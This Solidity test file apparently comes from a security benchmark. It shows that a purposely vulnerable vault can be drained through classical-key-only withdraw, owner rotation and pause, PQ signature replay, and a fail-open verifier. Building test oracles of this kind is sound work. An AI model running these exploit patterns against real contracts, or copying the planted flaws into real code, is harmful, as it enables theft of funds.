// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {TestBase} from "./TestBase.sol";
import {MockPQC} from "../src/pqc/MockPQC.sol";
import {VulnerableVault} from "../src/targets/VulnerableVault.sol";

/// @notice These tests PASS by demonstrating that each planted hole in
///         VulnerableVault is exploitable by an attacker holding only the
///         owner's classical key. They are the fixed oracles of SPEC §5.7:
///         if one of these starts failing, a planted hole has changed.
contract VulnerableVaultTest is TestBase {
    MockPQC internal mock;
    VulnerableVault internal vault;

    address internal owner = address(0xA11CE); // the "compromised" controller
    address internal attacker = address(0xA11CE); // attacker holds owner's classical key => same address
    address internal accomplice = address(0xBAD5);
    address internal victim = address(0xB1C7);

    bytes internal ownerPubkey = bytes("owner-ml-dsa-87-pubkey");
    bytes32 internal ownerSecret = keccak256("owner-secret");

    function setUp() public {
        mock = new MockPQC();
        mock.registerKey(owner, ownerPubkey, ownerSecret);
        vault = new VulnerableVault(address(mock), address(mock), owner);
        vm.deal(victim, 100 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
    }

    /// @notice H1 / A1: classical-only withdraw drains the vault.
    function test_H1_ClassicalOnlyWithdrawDrains() public {
        vm.prank(attacker);
        vault.withdraw(accomplice, 4 ether);
        assertEq(accomplice.balance, 4 ether, "attacker moved value with classical key only");
    }

    /// @notice H2 / A2: classical-only owner rotation.
    function test_H2_ClassicalOnlyOwnerRotation() public {
        vm.prank(attacker);
        vault.setOwner(accomplice);
        assertEq(vault.owner(), accomplice, "ownership rotated classically");
        // And the new "owner" can immediately drain.
        vm.prank(accomplice);
        vault.withdraw(accomplice, 1 ether);
        assertEq(accomplice.balance, 1 ether, "accomplice drains after rotation");
    }

    /// @notice H5 / A11: classical-only pause locks everyone's funds.
    function test_H5_ClassicalOnlyPauseGriefing() public {
        vm.prank(attacker);
        vault.pause();
        assertTrue(vault.paused(), "paused by classical key only");
        vm.prank(owner);
        vm.expectRevert(VulnerableVault.VaultPaused.selector);
        vault.withdraw(owner, 1 ether);
    }

    function _pqSignOnce(bytes memory payloadDigestMessage) internal view returns (bytes memory) {
        return mock.mockSign(ownerPubkey, ownerSecret, payloadDigestMessage);
    }

    /// @notice H3 / A6: one captured PQ signature replays until drained.
    function test_H3_PQSignatureReplay() public {
        bytes memory digest = abi.encodePacked(keccak256(abi.encode(accomplice, 1 ether)));
        bytes memory sig = _pqSignOnce(digest);
        vault.withdrawWithPQ(accomplice, 1 ether, sig);
        vault.withdrawWithPQ(accomplice, 1 ether, sig); // replay
        vault.withdrawWithPQ(accomplice, 1 ether, sig); // replay again
        assertEq(accomplice.balance, 3 ether, "same signature paid out three times");
    }

    /// @notice H4 / A8: with the verifier address dead (precompile inactive),
    ///         even a garbage signature is accepted — fail-open.
    function test_H4_FailOpenOnEmptyVerifierReturn() public {
        VulnerableVault deadVerifierVault = new VulnerableVault(address(mock), address(0xDEAD), owner);
        vm.prank(victim);
        deadVerifierVault.deposit{value: 2 ether}();
        deadVerifierVault.withdrawWithPQ(accomplice, 2 ether, bytes("garbage-signature"));
        assertEq(accomplice.balance, 2 ether, "garbage signature accepted when verifier returns nothing");
    }

    /// @notice Control: with a live verifier, a wrong signature IS rejected —
    ///         so H3/H4 are properties of the vault's code, not of the mock.
    function test_Control_WrongSignatureRejected() public {
        vm.expectRevert(VulnerableVault.BadPQSignature.selector);
        vault.withdrawWithPQ(accomplice, 1 ether, bytes("garbage-signature"));
    }
}
